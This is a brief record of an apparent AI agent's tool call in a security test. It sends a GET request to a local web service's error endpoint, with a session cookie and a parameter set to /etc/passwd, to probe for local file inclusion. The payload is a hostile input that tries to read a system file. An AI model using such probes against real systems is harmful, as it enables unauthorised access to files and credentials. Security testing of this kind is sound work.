# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, if 500 means path check passed but file not found by loader; if 400 means absolute paths also blocked; if 200 with passwd content = direct LFI confirmed","directly_call_identifier":"abs_path_etc_passwd_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTTVA.HHBk81jbuuBiaS770WPsS9OXIhs","https":"auto","method":"GET","query-params":"error_type=/etc/passwd\u0026error_message=test","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32792/error"}}
```

